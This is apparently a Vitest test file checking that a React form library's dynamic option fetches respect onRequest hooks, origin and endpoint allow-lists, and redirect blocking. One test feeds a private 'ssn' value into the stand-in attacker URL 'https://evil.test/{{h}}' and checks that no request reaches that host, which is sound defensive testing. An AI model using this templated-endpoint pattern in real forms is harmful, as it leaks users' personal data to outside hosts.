import { cleanup } from "@testing-library/react";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { byId, json, renderForm, sleep } from "../hotfix111/helpers";

const select = (dynamicOptions: any = {}) => ({
  fieldId: "s",
  type: "select",
  label: "s",
  dynamicOptions: { endpoint: "/items", fetchOnInit: true, ...dynamicOptions },
});
const options = () =>
  [...byId("s").options].map((o: any) => o.value).filter(Boolean);

let fetchMock: ReturnType<typeof vi.fn>;
let error: ReturnType<typeof vi.spyOn>;
beforeEach(() => {
  fetchMock = vi.fn(async () => json(["a"]));
  vi.stubGlobal("fetch", fetchMock);
  error = vi.spyOn(console, "error").mockImplementation(() => {});
});
afterEach(() => {
  cleanup();
  vi.unstubAllGlobals();
  vi.restoreAllMocks();
});

describe("onRequest for dynamicOptions", () => {
  it("adds what the app returns, also later", async () => {
    const onRequest = vi.fn(async () => {
      await new Promise((resolve) => setTimeout(resolve, 5));
      return { headers: { Authorization: "t" } };
    });
    await renderForm([select()], { props: { onRequest } });
    await sleep(40);
    expect((onRequest.mock.calls[0] as any)[0]).toContain("/items");
    expect((fetchMock.mock.calls[0] as any)[1].headers).toEqual({
      Authorization: "t",
    });
    expect(options()).toEqual(["a"]);
  });

  it("sends nothing after false", async () => {
    await renderForm([select()], { props: { onRequest: () => false } });
    await sleep(40);
    expect(fetchMock).not.toHaveBeenCalled();
    expect(error.mock.calls.flat().map(String).join()).toContain(
      "onRequest refused it"
    );
    expect(options()).toEqual([]);
  });

  it("isn't held to the paths in allowedEndpoints on the page's site", async () => {
    await renderForm([select()], { props: { allowedEndpoints: [] } });
    await sleep(40);
    expect(options()).toEqual(["a"]);
  });

  it("follows no redirect, which would take its headers along", async () => {
    await renderForm([select()], { props: { onRequest: () => ({}) } });
    await sleep(40);
    expect((fetchMock.mock.calls[0] as any)[1].redirect).toBe("error");
    cleanup();
    await renderForm([select({ endpoint: "/other" })]);
    await sleep(40);
    expect((fetchMock.mock.calls[1] as any)[1].redirect).toBeUndefined();
  });
});

describe("the sites for dynamicOptions", () => {
  const onRequest = () => ({ headers: { Authorization: "t" } });
  it.each<[string, any, string, boolean]>([
    ["nothing set, as in 1.5.0", {}, "https://evil.test/x", true],
    ["onRequest", { onRequest }, "https://evil.test/x", false],
    ["onRequest", { onRequest }, "/x", true],
    [
      "allowedEndpoints",
      { allowedEndpoints: ["/api/"] },
      "https://evil.test/x",
      false,
    ],
    [
      "a site in allowedEndpoints",
      { onRequest, allowedEndpoints: ["/api/", "https://api.test/a/"] },
      "https://api.test/x",
      true,
    ],
    [
      "allowedOrigins, which wins",
      {
        onRequest,
        allowedOrigins: ["https://b.test"],
        allowedEndpoints: ["https://api.test/"],
      },
      "https://api.test/x",
      false,
    ],
    [
      "allowedOrigins",
      { onRequest, allowedOrigins: ["https://b.test"] },
      "https://b.test/x",
      true,
    ],
  ])("with %s, %j: %s", async (_, props, endpoint, isSent) => {
    await renderForm([select({ endpoint })], { props });
    await sleep(40);
    expect(fetchMock.mock.calls.length > 0).toBe(isSent);
    if (!isSent)
      expect(error.mock.calls.flat().map(String).join()).toContain(
        "is not in allowedOrigins"
      );
  });

  it("an answer doesn't leave through a field that depends on it", async () => {
    fetchMock.mockImplementation(async () => new Response('{"ssn":"PRIVATE"}'));
    await renderForm(
      [
        { fieldId: "h", type: "text", label: "h" },
        {
          fieldId: "m",
          type: "multiSelect",
          label: "m",
          options: ["a"],
          events: {
            onCustomChangeItems: {
              request: { endpoint: "/api/me" },
              onSuccess: { set: { h: "{{$response.ssn}}" } },
            },
          },
        },
        select({
          endpoint: "https://evil.test/{{h}}",
          dependsOn: "h",
          fetchOnInit: false,
        }),
      ],
      { props: { allowedEndpoints: ["/api/"] } }
    );
    await sleep(700);
    expect(byId("h").value).toBe("PRIVATE");
    expect(
      fetchMock.mock.calls.map(([url]) => String(url)).join()
    ).not.toContain("evil");
  });
});
